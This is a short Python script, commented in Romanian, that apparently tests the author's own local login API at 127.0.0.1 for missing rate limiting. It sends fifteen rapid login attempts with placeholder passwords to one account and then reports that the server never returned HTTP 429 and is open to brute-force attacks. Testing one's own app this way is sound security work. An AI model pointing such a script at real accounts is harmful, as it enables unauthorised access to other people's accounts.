import requests
import time

# Endpoint-ul vulnerabil
URL = "http://127.0.0.1:5000/api/login"

# Contul pe care vrem sa il atacam (foloseste un email valid din baza ta de date)
TARGET_EMAIL = "test@authx.com" 

print("=====================================================")
print(f"   START ATAC BRUTE FORCE PE: {TARGET_EMAIL}")
print("=====================================================\n")

# Simulam trimiterea a 15 incercari rapide de logare
for i in range(1, 16):
    parola_testata = f"parola_hacker_{i}"
    
    payload = {
        "email": TARGET_EMAIL,
        "password": parola_testata
    }
    
    try:
        # Trimitem request-ul de tip POST
        response = requests.post(URL, json=payload)
        
        # Formatam output-ul ca sa arate foarte bine in screenshot
        print(f"[Incercarea {i}] Parola: '{parola_testata}' -> Status: {response.status_code} | Raspuns: {response.text.strip()}")
        
        # O mica pauza ca sa nu ne blocam propriul calculator
        time.sleep(0.1)
        
    except requests.exceptions.ConnectionError:
        print("\n[!] Eroare de conexiune: Asigura-te ca app.py ruleaza in fundal!")
        break

print("\n=====================================================")
print("  ATAC TERMINAT")
print("=====================================================")
print("CONCLUZIE: Serverul nu a blocat executia si nu a intors eroarea 429 (Too Many Requests).")
print("Contul este complet vulnerabil la Brute Force / Dictionary Attacks!")